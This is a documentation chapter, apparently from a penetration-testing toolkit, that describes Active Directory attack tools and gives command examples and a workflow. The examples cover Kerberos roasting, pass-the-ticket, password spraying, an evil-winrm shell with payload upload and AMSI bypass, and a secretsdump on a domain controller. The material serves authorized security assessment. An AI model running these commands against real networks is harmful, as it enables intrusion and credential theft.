# 13. Active Directory / Windows Assessment

Enumerate → find attack paths → escalate → persist. Most AD attack tooling is Windows-side;
the installer collects those binaries into `~/pentest-tools/windows/` for transfer.
Installed by `install.sh` categories `ad` (+ `networkattack` for Impacket/NetExec).

## Core tools

### BloodHound `[CORE]` + SharpHound `[CORE]`
Graph database of AD relationships; computes shortest attack paths to Domain Admin ("God mode" paths: Kerberoastable SPNs, ACL abuse, constrained delegation…).

```powershell
# on a compromised Windows host:
.\SharpHound.exe -c All,GPOLocalGroup -d corp.local
```
```bash
# on your attack box:
bloodhound          # GUI, import the *.zip collector output
```
*Install:* apt `bloodhound` where available; `SharpHound.exe` downloaded to `~/pentest-tools/windows/`.

### Rubeus `[CORE]`
Kerberos attack suite (C#): kerberoasting, AS-REP roasting, pass-the-ticket, overpass-the-hash, S4U abuse, ticket monitoring.

```powershell
.\Rubeus.exe kerberoast /stats /nowrap
.\Rubeus.exe asreproast /user:svc_nokerberoast
.\Rubeus.exe asktgt /user:admin /rc4:<ntlm-hash> /ptt
.\Rubeus.exe monitor /interval:30
```
*Install:* release binary → `~/pentest-tools/windows/Rubeus.exe` (build from source if no release).

### kerbrute `[CORE]`
Fast Kerberos user enumeration and password spraying — no auth required for enumeration.

```bash
kerbrute userenum -d corp.local --dc 10.0.0.5 users.txt
kerbrute passwordspray -d corp.local --dc 10.0.0.5 users.txt 'Welcome1'
```
*Install:* GitHub release → `kerbrute` on PATH.

### evil-winrm `[CORE]`
The comfortable WinRM shell: upload/download, PowerShell loading, AMSI bypass flag.

```bash
evil-winrm -i 10.0.0.5 -u admin -p 'Password'
evil-winrm -i 10.0.0.5 -u admin -H <ntlm-hash>
# inside: upload payload.exe; Bypass-4MSI; PS>
```
*Install:* `gem install evil-winrm`.

### enum4linux(-ng) `[CORE]`
SMB/NetBIOS enumeration without credentials (and with): users, shares, policies, RID cycling.

```bash
enum4linux-ng -A 10.0.0.5          # everything
```
*Install:* apt or pip `enum4linux-ng`.

### smbmap / smbclient `[CORE]`
SMB share browsing, recursive listing, downloads/uploads.

```bash
smbmap -H 10.0.0.5 -u guest -p ''
smbmap -H 10.0.0.5 -u user -p pass -R          # recursive listing
smbclient //10.0.0.5/SHARE -U user
```
*Install:* apt `smbmap smbclient`.

### CrackMapExec / NetExec `[CORE]`
Covered in docs/11 — the AD automation workhorse; core here too.

## Situational / niche

| Tool | Purpose | Notes |
|---|---|---|
| **ldapsearch / ldapdomaindump** | LDAP enumeration | `ldapsearch -x -H ldap://dc -b 'dc=corp,dc=local' '(objectClass=user)'` |
| **PowerView** | AD enumeration via PowerShell | part of PowerSploit clone |
| **PowerUpSQL** | SQL Server privesc & audit | clone |
| **rpcclient** | RPC enumeration | `rpcclient -U '' -N 10.0.0.5` → `enumdomusers`, `querydispinfo` |
| **snmpwalk / snmpcheck / onesixtyone** | SNMP enumeration | community strings → full config dumps |
| **swaks / smtp-user-enum** | SMTP user enumeration | VRFY/EXPN/RCPT probing |
| **Nishang** | PowerShell offensive toolkit | clone |
| **PowerUp (PowerSploit)** | Windows privesc checks (see docs/14) | |

## Typical AD workflow

```bash
# 1. no creds: enumerate
enum4linux-ng -A dc-ip
kerbrute userenum -d corp.local --dc dc-ip users.txt
GetNPUsers.py corp.local/ -dc-ip dc-ip -request      # AS-REP roast pre-auth users

# 2. with creds: map
bloodhound collection via SharpHound (on target)
crackmapexec smb 10.0.0.0/24 -u user -p pass --shares --loggedon-users

# 3. exploit paths BloodHound reveals
kerberoast (Rubeus/GetUserSPNs) → crack → escalate → secretsdump on DC
```
